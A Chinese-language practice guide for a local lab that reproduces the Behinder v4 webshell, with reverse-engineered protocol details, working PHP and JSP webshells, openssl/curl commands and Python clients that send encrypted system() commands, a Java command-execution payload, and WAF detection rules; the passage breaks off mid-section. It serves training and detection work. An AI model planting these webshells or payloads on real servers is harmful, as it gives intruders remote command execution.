# 冰蝎 v4 攻防闭环靶场

本地练习环境：PHP + Java 双服务端，从 getshell 到流量检测到 WAF 规则，端到端跑通。
所有服务只监听 127.0.0.1。

本文分三部分：**原理**（冰蝎为什么这样设计）→ **打法**（怎么把 shell 打进去）→ **检测**（怎么在流量里抓到它）。
所有结论都来自逆向 `Behinder.jar` 和它的 `data.db`，以及本靶场的实测，不是照抄网上的说法。

---

## 第一部分：原理

### 1.1 冰蝎是什么，和菜刀有什么本质区别

中国菜刀/蚁剑这类传统webshell管理工具，通信是**明文**（或简单 base64）：
请求里能直接看到 `eval($_POST["cmd"])`、`system("whoami")` 这些关键字。
WAF 只要匹配关键字就能拦。

冰蝎（Behinder）的核心改进是：**把要执行的整段 PHP/Java 代码加密后再传**。
请求体看起来是一坨随机 base64，没有任何明文关键字。
所以传统的"关键字匹配"WAF 对它完全失效——这是理解后面所有检测思路的前提。

一句话概括：**冰蝎不是隐藏了命令，而是把"命令 + 执行逻辑"整个加密后让服务端 eval/加载。**

### 1.2 通信全流程（四步）

```
[客户端]                                      [服务端 shell.php]
  1. 构造 PHP 代码：system("id") + encrypt 函数
  2. AES-128-ECB 加密 → base64
  3. HTTP POST（body = 那串 base64）  ──────►  Decrypt(base64_decode(body))
                                                   ↓ 得到明文 PHP
                                                 eval(明文)
                                                   ↓ 执行 system("id")
                                              结果 encrypt() 加密
  4. 收到 base64(AES(json))  ◄────────────────  echo 加密结果
     解密 → {"status":"...","msg":"..."}
     base64_decode(msg) → "uid=33(www-data)..."
```

关键点：
- 请求和响应**都加密**，中间人只看得到两坨 base64
- 服务端 shell 本身极短（PHP 版只有 3 行核心代码），不包含任何命令关键字
- 每次通信的"动作"不同（基本信息/命令/文件管理），但**传输协议完全一样**

### 1.3 密钥从哪来：MD5(密码) 前 16 位

逆向 `Utils.getKey()` 的字节码，只有两步：

```java
public static String getKey(String password) {
    return getMD5(password);   // 就是标准 MD5，32 位十六进制字符串
}
```

AES-128 需要 16 字节密钥，所以取 MD5 的前 16 个字符（即前 8 字节的十六进制表示，
实际当 ASCII 字符串用）。默认连接密码是 `rebeyond`：

```
MD5("rebeyond") = e45e329feb5d925b2351e66100b69fb1
                  └──── 前16位 ────┘
key = "e45e329feb5d925b"
```

这就是全靶场反复出现的那串密钥。**改连接密码 = 改密钥**，但冰蝎默认的这串是全网公开的，
很多攻击者懒得改——这既是我们的"攻"入口，也是"检"的突破口。

### 1.4 加密细节：AES-128-ECB + base64

从 `data.db` 的 `TransProtocol` 表里 dump 出的 PHP `default_aes` 协议定义：

```php
// 加密（客户端侧）
function Encrypt($data) {
    $key = "e45e329feb5d925b";
    return base64_encode(openssl_encrypt($data, "AES-128-ECB", $key, OPENSSL_PKCS1_PADDING));
}
// 解密（服务端 shell 里）
function Decrypt($data) {
    $key = "e45e329feb5d925b";
    return openssl_decrypt(base64_decode($data), "AES-128-ECB", $key, OPENSSL_PKCS1_PADDING);
}
```

三个技术特征：
- **ECB 模式**：无 IV，同样的明文块永远加密成同样的密文块。密码学上不安全，
  但对检测反而有用——密文长度一定是 16 字节的整数倍（分组对齐）
- **PKCS5Padding 填充**：补足到 16 字节边界
- **base64 外层**：密文是二进制，用 base64 包成可放在 HTTP body 里的文本

### 1.5 PHP shell 为什么只有 3 行

从 jar 里 `resource/server/shell.php` 提取的原始模板：

```php
<?php
@error_reporting(0);
    %s                                    // 生成服务端时填入 Decrypt 函数
    $post = %s(file_get_contents("php://input"));   // 填入函数名 Decrypt
    eval($post);
?>
```

"生成服务端"按钮做的事，就是把 `data.db` 里的 Decrypt 函数填进 `%s`，
得到本靶场的 `php/www/uploads/shell.php`：

```php
<?php
@error_reporting(0);
function Decrypt($data) {
    $key = "e45e329feb5d925b";
    return openssl_decrypt(base64_decode($data), "AES-128-ECB", $key, OPENSSL_PKCS1_PADDING);
}
$post = Decrypt(file_get_contents("php://input"));
eval($post);
?>
```

逐行拆：
- `@error_reporting(0)`：关掉所有报错，直接浏览器访问时一片空白（正常现象，不是坏了）
- `file_get_contents("php://input")`：读原始 POST body（不是 `$_POST`，因为它不是表单格式）
- `Decrypt(...)`：把 base64 密文解成明文 PHP 代码
- `eval($post)`：把明文当 PHP 执行 —— 这就是 getshell 的落点

所以**明文命令根本不经过网络**：客户端发的是 `system("id")` 的密文，服务端解密后才 eval。

### 1.6 请求体里真正装的是什么：payload 拼装

客户端不是只发 `system("id")` 一句话，而是发一个**完整的 PHP 脚本**。
逆向 `Params.getParamedPhp()` 看到的拼装逻辑：

```
1. 从 jar 里读 payload/php/Cmd.php（内置的命令执行功能类）
2. 把参数塞进去：$cmd = "base64(命令)"; $cmd = base64_decode($cmd);
3. 拼上调用：main($cmd, $path)
4. 拼上 Encrypt 函数定义（用于加密回显）
5. 整体 AES 加密 → base64 → POST
```

这就是为什么请求体有 500+ 字节——里面是一整套"命令执行 + 结果加密回显"的程序，
不只是几个字符的命令。我们脚本里简化成 `system()` + 明文回显，但原理一致。

### 1.7 JSP shell 的机制：加载 class 而不是 eval

PHP 能 `eval` 字符串，Java 不行。冰蝎的解法很巧妙（从 `shell.jsp` 模板看）：

```jsp
<%!
class U extends ClassLoader {
    public Class g(byte[] b) { return super.defineClass(b, 0, b.length); }
}
%>
<%
if (request.getMethod().equals("POST")) {
    // 读 POST body
    byte[] body = ...;
    // 解密得到 class 字节码
    byte[] clsBytes = Decrypt(body);
    // 自定义 ClassLoader 加载这个类，实例化后调用 equals(pageContext)
    new U(this.getClass().getClassLoader()).g(clsBytes)
        .newInstance().equals(pageContext);
}
%>
```

关键点：
- 客户端发的是**编译好的 Java class 字节码**（AES 加密后），不是源码
- 服务端用 `defineClass` 把它加载进 JVM
- 约定的入口是 `equals(Object obj)` 方法，参数是 `pageContext`（能拿到 request/response/session）
- payload 在 `equals()` 里执行命令、写回 response

我们自写的 `java/payload/Cmd.java` 就是照这个约定写的。

**踩坑记录**：payload 必须 `javac --release 8` 编译。
本机 Java 17 默认编出的 class 是 major version 61，Tomcat 9 跑在 Java 8 上只认到 52，
直接报 `ClassFormatError: Truncated class file`。加 `--release 8` 后编出 major 52 才正常。

### 1.8 硬编码指纹：客户端改不掉的部分

从 `Constants.userAgents` 数组 dump 出 10 条 UA，是客户端内置的：

```java
"Mozilla/5.0 (Macintosh; Intel Mac OS X 11_2_3) AppleWebKit/537.36 Chrome/89.0.4389.114 Safari/537.36"
"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/99.0.4844.74 Safari/537.36 Edg/99.0.1150.55"
"Mozilla/5.0 (Windows NT 6.3; Trident/7.0; rv:11.0) like Gecko"
... 共 10 条
```

以及固定的 Accept 头：`application/json, text/javascript, */*; q=0.01`

这些是**检测规则的基础**——内容加密看不见，但请求头骗不了人（除非攻击者改客户端源码）。
但要记住 WAF 设计的第一条教训：**完全由攻击者控制的特征只能当弱信号**，
改个 UA 就绕过了。所以后面规则给分很低，必须组合。

---

## 第二部分：打法

### 2.1 起环境

```bash
cd /Users/liyuhang/代码库/靶场/behinder-lab
docker compose -p behinder-php -f php/compose.yml up -d      # PHP: 8921
docker compose -p behinder-tomcat -f java/compose.yml up -d  # Java: 8922
```

第一次跑或隔天容器停了，都执行这两条。验证：

```bash
curl -sS -o /dev/null -w "PHP %{http_code}\n" http://127.0.0.1:8921/uploads/shell.php
curl -sS -o /dev/null -w "JSP %{http_code}\n" http://127.0.0.1:8922/shell.jsp
```

两条都返回 200 就正常。**直接浏览器访问 shell.php 显示空白是对的**——
`@error_reporting(0)` 关了报错，GET 请求没有 body 也没东西可 eval。

### 2.2 打法 A：纯手工（不用任何工具，最适合理解原理）

前提：shell.php 已经在 `php/www/uploads/` 下（靶场预置好了）。
如果模拟"从上传漏洞打进来"，可以用 upload 入口：

```bash
curl -F "file=@php/www/uploads/shell.php" http://127.0.0.1:8921/
# 返回 OK: /uploads/shell.php
```

然后手工发加密命令，一条命令走完全流程：

```bash
# 第 1 步：构造明文 payload（就是一段 PHP 代码）
printf '@error_reporting(0);system("id");' > /tmp/raw.txt

# 第 2 步：AES-128-ECB 加密 + base64
#   -K 后面是密钥的十六进制：e45e329feb5d925b 的 ASCII hex = 65343565333239666562356439323562
#   -a 输出 base64，-A 不换行（HTTP body 不能夹换行）
openssl enc -aes-128-ecb -e -K 65343565333239666562356439323562 -nosalt -a -A \
  -in /tmp/raw.txt -out /tmp/body.txt

# 第 3 步：POST 给 shell
curl -sS -X POST --data-binary @/tmp/body.txt http://127.0.0.1:8921/uploads/shell.php
```

实测输出：

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

把 `system("id")` 换成别的命令就能执行任意指令。比如读文件：

```bash
printf '@error_reporting(0);system("cat /etc/hostname");' | \
  openssl enc -aes-128-ecb -e -K 65343565333239666562356439323562 -nosalt -a -A > /tmp/body.txt
curl -sS -X POST --data-binary @/tmp/body.txt http://127.0.0.1:8921/uploads/shell.php
```

**为什么这里响应是明文，不是加密的？**
因为我们的 payload 直接 `system()` 输出，没调用 `encrypt()`。
真正的冰蝎客户端会在 payload 里拼上 `encrypt(json_encode($result))`，
所以真实冰蝎的响应也是加密的（见 1.2 的第 4 步）。
我们脚本 `behinder_client.py` 复刻了完整的加密响应流程，手工这条是简化版。

### 2.3 打法 B：脚本复现（stdlib，零依赖）

```bash
python3 gen_shell.py                     # 重新生成 PHP shell（覆盖写入）
python3 behinder_client.py "id"          # PHP getshell，完整加密请求+加密响应
python3 behinder_client.py "ls -la /"    # 换任意命令
python3 behinder_client_jsp.py "id"      # Java getshell（class 字节码方式）
python3 analyze_traffic.py               # 流量特征分析 + 防误报验证
```

`behinder_client.py` 逐层拆解：

```
整体：发一条命令 → 拿到明文结果
├─ KEY = hashlib.md5(b"rebeyond").hexdigest()[:16]
│    对应 1.3，算密钥
├─ aes_ecb_b64(data_bytes, key, decrypt)
│    调 openssl 命令做 AES，避免装 pycryptodome（Python 由 uv 管理，不能随便 pip install）
│    decrypt=True 时走 -d，否则走 -e
├─ build_payload(cmd)
│    生成 PHP 源码：encrypt 函数定义 + system(cmd) + json 封装
│    对应 1.6 的 payload 拼装
└─ execute(cmd)
     加密 payload → POST → 解密响应 → base64_decode(msg) → 命令输出
```

`behinder_client_jsp.py` 的差异：
- 发的不是 PHP 源码，而是 `java/payload/Cmd.class` 的字节码（见 1.7）
- 命令通过 URL 参数 `?c=id` 传（payload 里 `req.getParameter("c")` 读取）
- 回显是我们 payload 自己 base64 的明文（真实冰蝎会用 AES 加密）

### 2.4 打法 C：GUI 客户端手动练

Java 17 不自带 JavaFX，本项目用本地 SDK 挂载启动。先试 21（新版兼容 macOS）：

```bash
cd /Users/liyuhang/代码库/靶场/behinder-lab
java --module-path javafx-sdk-21.0.2/lib \
     --add-modules javafx.controls,javafx.fxml,javafx.swing,javafx.web \
     -jar Behinder_v4.0.5/Behinder.jar
```

**GUI 稳定性踩坑**（实测记录）：
- JavaFX 17.0.2 在这台 macOS 上会崩溃，报
  `NSInternalInconsistencyException: 0x0 is an invalid NSTrackingRectTag`，
  栈里是 `libglass.dylib` → AppKit。原因是旧版 JavaFX 的 native 库和新 macOS 不兼容。
- 换成 21.0.2 后不再报这个异常，但窗口仍可能因为桌面环境抢焦点而退出
  （`Timeout while waiting for app reactivation`）。如果想稳定练 GUI，
  最省事的办法是装一个带 JavaFX 的完整 JDK（如 Liberica Full / Zulu FX），
  双击 jar 打开，别从后台任务里启动。
- **GUI 不稳定不影响练习**：打法 A/B 完全不依赖 GUI，协议和原理都跑通了。

连接配置（如果 GUI 能开）：
- 右键新增 → URL：`http://127.0.0.1:8921/uploads/shell.php`
- 密码：`rebeyond`
- 传输协议：`default_aes`
- 连上后能玩：基本信息、文件管理、虚拟终端、数据库管理、socks 代理、反弹 shell、内存马注入

### 2.5 Java 侧对比

```bash
python3 behinder_client_jsp.py "id; echo ---; whoami"
```

实测输出是 `root`——因为 `tomcat:9-jdk8` 镜像默认用 root 跑。
真实环境里 Tomcat 应该用非 root 用户运行，这里是为了练习方便。
对比 PHP 侧的 `www-data`，能直观看到"不同中间件的 getshell 权限差异"。

---

## 第三部分：检测

### 3.1 冰蝎流量长什么样

抓一次真实请求（`analyze_traffic.py` 会打印）：

```
请求体：m7nCS8n4OZG9akdDlxm6OR5RsSZ3c+n3DZyENODc3ejw23V5rYTjxfn2eZGu6WZt02FYsbh/9BBL2vG5...
请求头：User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/99.0.4844.74 ...
        Accept: application/json, text/javascript, */*; q=0.01
```

可提取的特征：
1. body 是长 base64 块（弱信号：正常 API 也传 base64）
2. base64 解码后长度是 16 的倍数（AES 分组对齐，中信号）
3. UA 命中冰蝎内置的 10 条（中信号：改 UA 可绕过）
4. Accept 是固定组合（中信号：也是攻击者可控）
5. 目标是 .php/.jsp 脚本 + body 不是 `a=b&c=d` 表单结构（中信号）

### 3.2 单特征不行，必须组合打分

`analyze_traffic.py` 用上面 5 条打分：

```
场景 A · 冰蝎真实请求：25+30+30+25+20 = 130 分 → 超阈值，拦截
场景 B · 正常 base64 上传：只有 25 分 → 放行
```

这就是 waf-lab 的评分制思路（对齐 ModSecurity CRS）：
单条规则只贡献证据分，多个弱信号叠加过阈值才拦。
**一条 base64 规则就拦**的 WAF，会因为正常业务天天传 base64 而被运维关掉。

### 3.3 已写入 waf-lab 的规则

追加在 `/Users/liyuhang/代码库/waf-lab/rules/default.rules`（改前已备份 `default.rules.bak-behinder-*`）：

```
3030 | Webshell工具 · 冰蝎默认UA池 | header.user-agent | lower | log | 35 | ...
3031 | Webshell工具 · 冰蝎固定Accept | header.accept | raw | log | 45 | ...
```

验证：

```bash
cd /Users/liyuhang/代码库/waf-lab
python3 tools/verify_behinder.py
```

实测结果：

```
冰蝎默认 UA + Accept  → 命中 3030+3031，总分 80 → log
冰蝎改了 UA           → 只命中 3031，总分 45 → log
正常浏览器 JSON API   → 零命中，0 分 → pass
```

**注意 80 分低于 100 阈值，所以这两条只记日志不拦截**——这是刻意的防误报设计。
要真拦，三选一：

1. 把阈值调到 80（Webshell 场景专用 profile）
2. 给 3030 提到 55，两条叠加解到 100
3. 接入 `analyze_traffic.py` 的联合打分（含 AES 分组对齐等 body 结构特征）

### 3.4 检测的局限性（认知纠错）

必须承认的事实：
- 冰蝎的内容加密**理论上不可检**——如果攻击者改了 UA/Accept，又用冷门路径，
  纯文本正则的 WAF 抓不到
- 3030/3031 抓的是"懒得改客户端"的攻击者，这是实战中很大一部分，但不是全部
- 真正可靠的方向是：行为检测（异常进程树、Web 目录新文件）、
  TLS 指纹（JA3）、以及服务端文件完整性监控——这些超出本靶场范围

别把 80 分的弱信号规则吹成"能防冰蝎"，它只是让攻击者多一步成本。

---

## 第四部分：脚本逐个拆

这一节把五个脚本拆到"能自己改"的程度。每个脚本按同一顺序讲：
**整体干什么 → 逐函数 → 逐变量 → 逐语法点 → 踩坑**。
Python 都是标准库，不装任何包（机器上的 Python 由 uv 管理，外置包会报
`externally-managed-environment`，所以刻意只用 stdlib + 系统 openssl 命令）。

### 4.1 gen_shell.py —— 生成 PHP shell

#### 整体干什么

把冰蝎的 3 行 shell 模板 + 密钥拼起来，写出 `php/www/uploads/shell.php`。
跑一次就得到一个能被冰蝎 v4 客户端连接的 webshell。

#### 逐变量拆

```python
PASSWORD = "rebeyond"
KEY = hashlib.md5(PASSWORD.encode()).hexdigest()[:16]
```

- `PASSWORD`：连接密码。冰蝎 v4 默认就是这个，改这里等于改 shell 的密钥
- `PASSWORD.encode()`：str → bytes。Python 3 的 `hashlib.md5()` 只吃 bytes，不吃 str，
  漏掉 `.encode()` 会报 `TypeError: Strings must be encoded before hashing`
- `hexdigest()` vs `digest()`：前者是 32 个字符的十六进制字符串（`e45e...fb1`），
  后者是 16 个原始字节。冰蝎把 MD5 当**字符串**用，所以取前者再 `[:16]`
- `[:16]`：切片，取前 16 个字符。这就是 AES-128 的 key

```python
DECRYPT_FUNC = '''function Decrypt($data) {...}''' % KEY
```

- 三引号 `'''...'''`：多行字符串，里面能直接写 PHP 代码不用转义换行
- 末尾的 `% KEY`：老式字符串格式化。`%s` 占位符被 KEY 填进去。
  这里 PHP 代码里有 `$data` 的 `$`，**不能用 f-string**——f-string 会把 `{...}` 当表达式，
  而 PHP 里到处是花括号。所以用 `%` 格式化最省事

```python
TEMPLATE = '''<?php
@error_reporting(0);
%s
$post=Decrypt(file_get_contents("php://input"));
eval($post);
?>'''
```

这就是从 `Behinder.jar` 里 `resource/server/shell.php` 抠出来的原始模板，
`%s` 是客户端"生成服务端"时填解密函数的位置。

#### 逐函数拆

`gen()` 只做三件事：

```python
shell = TEMPLATE % DECRYPT_FUNC      # ① 把解密函数填进模板
print(shell)                         # ② 打印出来给人看
with open("php/www/uploads/shell.php","w") as f:
    f.write(shell)                   # ③ 写文件
```

- `with open(...) as f`：`with` 是上下文管理器，代码块结束后自动 `f.close()`。
  不用手动关文件，异常时也不会泄漏文件句柄
- `"w"` 模式：覆盖写。重复跑脚本不会追加内容
- 路径是相对路径，所以**必须在 `behinder-lab/` 目录下跑**，否则找不到 `php/www/uploads/`

#### 踩坑

- 如果改了 PASSWORD，必须**同时**改客户端连接密码，否则解密出来是乱码，
  `eval` 直接失败，请求返回空

### 4.2 behinder_client.py —— PHP 协议客户端（核心）

#### 整体干什么

一行命令完成完整冰蝎通信：构造 PHP payload → AES 加密 → POST → 解密响应 → 打印结果。

```
python3 behinder_client.py "id"
→ 打印 uid=33(www-data) ...
```

#### 逐变量拆

```python
PASSWORD = "rebeyond"
KEY = hashlib.md5(PASSWORD.encode()).hexdigest()[:16]
SHELL_URL = "http://127.0.0.1:8921/uploads/shell.php"
```

和 gen_shell.py 一样。`SHELL_URL` 单独提出来，改目标只要改这一行。

#### 函数 1：`aes_ecb_b64(data_bytes, key, decrypt=False)`

```python
def aes_ecb_b64(data_bytes, key, decrypt=False):
    op = "-d" if decrypt else "-e"
    key_hex = key.encode().hex()
    proc = subprocess.run(
        ["openssl", "enc", "-aes-128-ecb", op, "-K", key_hex, "-nosalt"],
        input=data_bytes, capture_output=True, check=True,
    )
    return base64.b64encode(proc.stdout).decode() if not decrypt else proc.stdout
```

逐点拆：

- `op = "-d" if decrypt else "-e"`：三元表达式。`decrypt=True` 用 `-d`（解密），
  否则 `-e`（加密）。openssl enc 用这两个参数切换方向
- `key.encode().hex()`：把 16 字符的 key 转成 32 字符的十六进制。
  `"e45e...".encode().hex()` → `"65343565..."`。openssl 的 `-K` 参数要求十六进制形式，
  不能直接喂 ASCII 字符串
  - 这就是为什么手工打法里那串 hex 看起来很怪——它就是 `e45e329feb5d925b`
    每个字符的 ASCII 码拼起来的
- `subprocess.run([...])`：用列表传参数（不是拼字符串），避免 shell 注入和空格问题
- `input=data_bytes`：把明文/密文通过**标准输入**喂给 openssl，不写临时文件。
  这样二进制数据（密文可能含 `\x00`）不会在命令行里被截断
- `capture_output=True`：捕获 stdout/stderr，不打印到屏幕
- `check=True`：openssl 返回非 0 就抛异常，不会静默继续
- `-nosalt`：关键参数。不加的话 openssl 会在密文前面插 8 字节 "Salted__" 前缀，
  而 PHP 的 `openssl_encrypt` 不加盐 → 两边对不上，解密全是乱码
- 最后一行是另一个三元表达式：
  - 加密时：`proc.stdout` 是二进制密文 → `base64.b64encode(...).decode()` 转成字符串
  - 解密时：输入已经是 base64 解码后的 bytes，输出直接是明文 bytes，不用再编码

**为什么用 openssl 命令而不是 Python 库？**
Python 标准库没有 AES。`pycryptodome` 要装包，但这台机器的 Python 由 uv 管理，
`pip install` 会报 `externally-managed-environment`。openssl 命令行 macOS/Linux 都自带，
一行 subprocess 就解决，还能跨机器跑。

#### 函数 2：`build_payload(cmd)` —— 拼 PHP 代码

```python
def build_payload(cmd):
    php = r'''@error_reporting(0);
function encrypt($data){
    $key="%s";
    return base64_encode(openssl_encrypt(...));
}
ob_start(); system("%s"); $r = ob_get_contents(); ob_end_clean();
$result = array("status"=>base64_encode("success"), "msg"=>base64_encode($r));
echo encrypt(json_encode($result));
'''
    return php % (KEY, cmd.replace("\\", "\\\\").replace('"', '\\"'))
```

- `r'''...'''`：raw string（前缀 r）。反斜杠不转义，写正则和 PHP 转义时省事
- 两个 `%s`：第一个填 KEY（PHP 里的 encrypt 函数用），第二个填命令
- `ob_start()` / `ob_get_contents()` / `ob_end_clean()`：PHP 的输出缓冲三件套。
  `system()` 直接把结果打印到输出流，这三步把它**捕获到变量** `$r` 里，
  才能塞进 json 回显。不捕获的话结果会直接混在响应里，没法加密
- `json_encode($result)` + `encrypt(...)`：复刻冰蝎的响应格式——
  `{"status":"...","msg":"..."}` 整体 AES 加密后 echo
- `cmd.replace("\\", "\\\\").replace('"', '\\"')`：转义。
  命令要塞进 PHP 的双引号字符串 `system("%s")`，
  如果命令里本身有引号或反斜杠，会破坏 PHP 语法。
  - 先替换 `\` → `\\`（反斜杠本身要先转义）
  - 再替换 `"` → `\"`（双引号转义）
  - **顺序不能反**：先转 `"` 会引入新的 `\`，再转 `\` 就把刚加的转义符也转义了
  - 这是所有"把用户输入拼进另一种语言字符串"场景的通病

#### 函数 3：`execute(cmd, url=SHELL_URL, verbose=False)`

```python
payload = build_payload(cmd).encode()          # ① PHP 源码 → bytes
body = aes_ecb_b64(payload, KEY)              # ② 加密 → base64 字符串
req = urllib.request.Request(
    url, data=body.encode(),                   # ③ body 变回 bytes
    headers={"User-Agent": "..."},             # ④ 伪装 UA（冰蝎默认池里的一条）
    method="POST",
)
resp = urllib.request.urlopen(req, timeout=10).read()   # ⑤ 发请求，读响应
plain = aes_ecb_b64(base64.b64decode(resp), KEY, decrypt=True).decode(...)
obj = json.loads(plain)                        # ⑥ json 字符串 → dict
out = base64.b64decode(obj["msg"]).decode(...) # ⑦ 两层 base64 解码
```

逐点拆：

- `.encode()`：str → bytes（默认 UTF-8）。HTTP body 必须是 bytes
- `urllib.request.Request(...)`：构造请求对象。`data=` 一给就自动变成 POST
- `headers` 里的 UA：正是 WAF 规则 3030 抓的那条。这里故意用默认 UA 复现冰蝎流量
- `timeout=10`：超时兜底。不设的话对面不响应会一直挂住
- 第 ⑥⑦ 步的**两层解码**是最容易晕的地方：
  ```
  响应 = base64( AES( json({"msg": base64(命令输出)}) ) )
                 ↑解密外层        ↑再解这层才是明文
  ```
  - 先 `base64.b64decode(resp)`：去掉外层 base64，得到 AES 密文
  - `aes_ecb_b64(..., decrypt=True)`：解密得到 json 字符串
  - `json.loads(plain)`：字符串 → Python dict
  - `base64.b64decode(obj["msg"])`：解内层 base64，得到命令输出
- `import json` 写在函数内部（第 64 行）而不是文件顶部：功能上没区别，
  但风格上一般放顶部。这里不影响运行

#### `if __name__ == "__main__":` 块

```python
cmd = " ".join(sys.argv[1:]) or "id"
```

- `sys.argv[1:]`：命令行参数列表，跳过第 0 个（脚本名本身）。
  比如 `python3 behinder_client.py ls -la /` → `["ls", "-la", "/"]`
- `" ".join(...)`：用空格拼成一个字符串 → `"ls -la /"`
- `or "id"`：`or` 的短路特性。前面是空字符串（没传参数）时用默认值 `"id"`。
  这是 Python 里写默认参数的常见手法

#### 踩坑记录

- 早期版本响应解密报 `binascii.Error: Invalid base64-encoded string`，
  原因是服务端 payload 里 `encrypt()` 的填充方式（`OPENSSL_PKCS1_PADDING`）
  和客户端 openssl 默认行为不一致。确认两边都是 AES-128-ECB + PKCS5 后解决
- 命令里有中文时，`decode("utf-8", "replace")` 的 `"replace"` 会把非法字节替换成 `?`。
  正常 UTF-8 输出不受影响

### 4.3 behinder_client_jsp.py —— JSP 协议客户端

#### 和 PHP 版的本质差异

| | PHP 版 | JSP 版 |
|---|---|---|
| 发什么 | PHP 源码字符串 | 编译好的 class 字节码 |
| 服务端怎么执行 | `eval(明文)` | `defineClass` 加载 + 调 `equals()` |
| 命令怎么传 | 拼进 PHP 源码 | URL 参数 `?c=...` |
| 回显怎么来 | payload 里 `encrypt(json)` | payload 里 `base64(out)` 直接写 response |

#### 逐函数拆

```python
KEY = hashlib.md5(b"rebeyond").hexdigest()[:16]
CLASS_PATH = "java/payload/Cmd.class"
```

注意这里是 `b"rebeyond"`（bytes 字面量），PHP 版是 `PASSWORD.encode()`。
两种写法等价——hashlib 都吃 bytes。

`enc(data)` 和 PHP 版的 `aes_ecb_b64` 前半段一样，只是少了 base64 编码那步的分支
（只做加密，不做解密）。

`execute(cmd)` 的核心三行：

```python
class_bytes = open(CLASS_PATH, "rb").read()   # "rb" = 二进制读，class 不是文本
body = enc(class_bytes)                       # 加密整个 class 字节码
url = SHELL_URL + "?c=" + quote(cmd)          # 命令走 URL 参数
```

- `"rb"` 的 `b` 不能少：class 是二进制文件，用文本模式读会遇到编码错误
- `quote(cmd)`：URL 编码。命令里的空格、分号、`$` 等在 URL 里是特殊字符，
  不编码会被截断或误解。`quote("id; whoami")` → `id%3B%20whoami`
- `resp` 的解码是**单层的**：
  ```
  响应 = base64(命令输出)   ← 我们自写 payload 这么回显的
  ```
  所以只要 `base64.b64decode(resp)` 一次。真实冰蝎的 Java payload 会 AES 加密回显，
  那就和 PHP 版一样要解两层

#### 踩坑

- class 字节码大小会打印出来（实测 2404 字节）。如果报
  `ClassFormatError: Truncated class file`，九成是 JDK 版本问题——
  用 `javac --release 8` 重编，别用默认的 Java 17

### 4.4 java/payload/Cmd.java —— Java 侧命令执行 payload

#### 整体干什么

这是**我们照冰蝎约定写的**类，替代冰蝎内置 payload。
shell.jsp 解密出的字节码就是它，加载后调用 `equals()` 执行命令。

#### 为什么入口是 `equals(Object)` 而不是 main

冰蝎的 shell.jsp 模板最后一行是：

```java
new U(...).g(Decrypt(body)).newInstance().equals(pageContext);
```

它 new 出实例后调 `equals(pageContext)` —— 用 `equals` 是为了让代码看起来无害
（重载 `equals` 是 Java 的常规操作，不引人怀疑）。我们的类必须提供同名方法才能被触发。

#### 逐段拆

```java
PageContext pc = (PageContext) obj;
HttpServletRequest req = (HttpServletRequest) pc.getRequest();
HttpServletResponse resp = (HttpServletResponse) pc.getResponse();
String cmd = req.getParameter("c");
if (cmd == null) cmd = "id";
```

- `obj` 就是 shell.jsp 传进来的 `pageContext`。强转成 `PageContext` 后能拿到
  request/response/session 三个 Web 上下文对象
- `req.getParameter("c")`：读 URL 里的 `?c=id`，对应客户端的 `quote(cmd)`
- `if (cmd == null) cmd = "id"`：没传参数时的默认值

```java
if (System.getProperty("os.name").toLowerCase().contains("win")) {
    cmds.add("cmd.exe"); cmds.add("/c");
} else {
    cmds.add("/bin/sh"); cmds.add("-c");
}
cmds.add(cmd);
ProcessBuilder pb = new ProcessBuilder(cmds);
pb.redirectErrorStream(true);
Process p = pb.start();
```

- `ProcessBuilder`：Java 起子进程的标准方式。用 List 传参（不是拼一个字符串），
  这样命令里的空格不会被引号搞乱
- `cmd.exe /c` 和 `/bin/sh -c`：Windows 和 Linux 的命令解释器开关
- `redirectErrorStream(true)`：把 stderr 合并到 stdout，
  否则命令报错时读不到错误信息

```java
byte[] buf = new byte[4096]; int n;
while ((n = p.getInputStream().read(buf)) > 0) bos.write(buf, 0, n);
```

- `read(buf)` 一次读最多 4096 字节，返回读到的字节数 `n`，读完返回 -1
- `while ((n = ...) > 0)`：边读边写进 `ByteArrayOutputStream`，
  直到没有数据。这是 Java 读流的标准循环，Python 里对应 `while True: chunk = f.read(4096)`

```java
String b64 = Base64.getEncoder().encodeToString(out.getBytes("UTF-8"));
resp.getWriter().write(b64);
```

- 把命令输出 base64 后直接写进 response。客户端解一次 base64 就拿到明文
- **和真实冰蝎的差异**：真实 payload 用 AES 加密回显（和 PHP 版一样），
  这里简化成 base64 明文，是为了让你在客户端脚本里能看到"解密"这一层是怎么工作的。
  要改成 AES 加密，把这两行换成 `encrypt()` 调用即可

#### 编译命令（必须记）

```bash
javac --release 8 -cp "Behinder_v4.0.5/Behinder.jar:/Users/liyuhang/代码库/靶场/java-memshell/libs/tomcat-embed-core-9.0.46.jar" \
      -d java/payload java/payload/Cmd.java
```

- `--release 8`：生成 Java 8 能加载的 class（major 52）。本机 Java 17 默认生成 major 61，
  Tomcat 9 跑在 Java 8 上会报 `ClassFormatError`
- classpath 两个 jar：Behinder.jar 里有 `javax.servlet.jsp.PageContext`，
  tomcat-embed-core 里有 `HttpServletRequest/Response`。少了哪个都编译不过

### 4.5 analyze_traffic.py —— 流量特征分析与验证

#### 整体干什么

自己发一次冰蝎请求 + 一次正常请求，用 5 条特征分别打分，
验证"组合能拦冰蝎、单特征不误伤正常业务"。

#### 逐变量拆（特征定义）

```python
B64_RE = re.compile(r"^[A-Za-z0-9+/]+={0,2}$")
```

- `re.compile()`：预编译正则，后面反复用不用每次重编
- `^[A-Za-z0-9+/]+={0,2}$`：
  - `^...$`：从头到尾完整匹配（不是"包含"）
  - `[A-Za-z0-9+/]+`：base64 字符集，至少一个字符
  - `={0,2}`：结尾允许 0~2 个等号（base64 的 padding）

```python
UA_POOL = [ "...", "..." ]        # 从 Constants.userAgents dump 出的（这里只放 2 条作代表）
ACCEPT = "application/json, text/javascript, */*; q=0.01"
```

这两条是硬编码指纹，对应原理 1.8 和 WAF 规则 3030/3031。

#### 核心函数：`score_request(headers, body, target)`

五条特征逐个判断，命中就 `total += 分数`、`hits.append(说明)`：

```python
# F1: base64 块
if len(body) >= 32 and B64_RE.match(body):
    hits.append("F1 base64块(+25)"); total += 25
```

分号 `;` 把两条语句写在一行——Python 允许，但不推荐（可读性差）。
这里是为了紧凑，等价于两行。

```python
# F2: AES 分组对齐
try:
    raw = base64.b64decode(body, validate=True)
    if len(raw) > 0 and len(raw) % 16 == 0:
        hits.append("F2 AES分组对齐(+30)"); total += 30
except Exception:
    pass
```

- `validate=True`：严格模式。base64 里有非法字符就抛异常，
